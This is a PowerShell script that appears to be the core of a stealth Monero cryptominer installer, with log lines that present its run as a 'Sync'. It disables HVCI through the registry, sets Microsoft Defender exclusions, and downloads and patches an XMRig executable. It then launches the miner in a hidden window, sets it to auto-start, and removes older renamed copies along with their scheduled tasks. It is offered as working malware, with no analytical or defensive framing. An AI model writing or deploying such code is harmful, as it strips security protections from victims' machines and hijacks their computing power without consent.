# main.ps1
function Disable-HVCI {
    $regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity"
    if (Test-Path $regPath) {
        $val = Get-ItemProperty -Path $regPath -Name "Enabled" -ErrorAction SilentlyContinue
        if ($val -and $val.Enabled -ne 0) {
            Set-ItemProperty -Path $regPath -Name "Enabled" -Value 0 -ErrorAction SilentlyContinue
            Write-Log "HVCI disabled. Reboot required."
        }
    }
}

function Start-XmrigProcess {
    $process = Get-Process -Name $Global:CURRENT_NAME -ErrorAction SilentlyContinue
    if ($process) {
        Write-Log "Miner already running (PID: $($process.Id))"
        return
    }
    $exePath = $Global:XmrigExe
    if (-not (Test-Path $exePath)) {
        Write-Log "$($Global:CURRENT_NAME).exe not found" "ERROR"
        return
    }
    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
    $arguments = "-B -c `"$($Global:ConfigFile)`""
    Write-Log "Starting $($Global:CURRENT_NAME).exe with: $arguments"
    $proc = Start-Process -FilePath $exePath -ArgumentList $arguments -WorkingDirectory $Global:CURRENT_DIR -WindowStyle Hidden -PassThru
    Start-Sleep -Seconds 2
    if ($proc -and (Get-Process -Id $proc.Id -ErrorAction SilentlyContinue)) {
        Write-Log "Miner started (PID: $($proc.Id))"
    } else {
        Write-Log "Miner failed to start" "ERROR"
    }
}

Write-Log "=== Sync started ==="
if ($Global:CURRENT_NAME -ne $Global:OLD_NAME) {
    Write-Log "Migration: CURRENT=$($Global:CURRENT_NAME), OLD=$($Global:OLD_NAME)"
    $oldProcess = Get-Process -Name $Global:OLD_NAME -ErrorAction SilentlyContinue
    if ($oldProcess) {
        Stop-Process -Name $Global:OLD_NAME -Force -ErrorAction SilentlyContinue
        Write-Log "Stopped old process: $($Global:OLD_NAME)"
    }
    Unregister-ScheduledTask -TaskName $Global:OLD_NAME -Confirm:$false -ErrorAction SilentlyContinue
    Write-Log "Unregistered old task: $($Global:OLD_NAME)"
    $oldDirTrimmed = $Global:OLD_DIR
    $oldProcName = "$($Global:OLD_NAME).exe"
    Remove-DefenderExclusions -Path $oldDirTrimmed -Process $oldProcName
    Write-Log "Removed old Defender exclusions"
    if (Test-Path $oldDirTrimmed) {
        Remove-Item -Path $oldDirTrimmed -Recurse -Force -ErrorAction SilentlyContinue
        Write-Log "Old directory removed: $oldDirTrimmed"
    }
}
Write-Log "Setting Defender exclusions..."
Set-DefenderExclusions
Write-Log "Disabling HVCI..."
Disable-HVCI
Start-Sleep -Seconds 3
Write-Log "Checking for updates..."
Invoke-XmrigDownload
Write-Log "Patching executable..."
Invoke-ResourcePatch
Write-Log "Generating config..."
New-XmrigConfig
Write-Log "Starting miner..."
Start-XmrigProcess
Write-Log "Configuring auto-start..."
Set-AutoStart
Write-Log "=== Sync completed ==="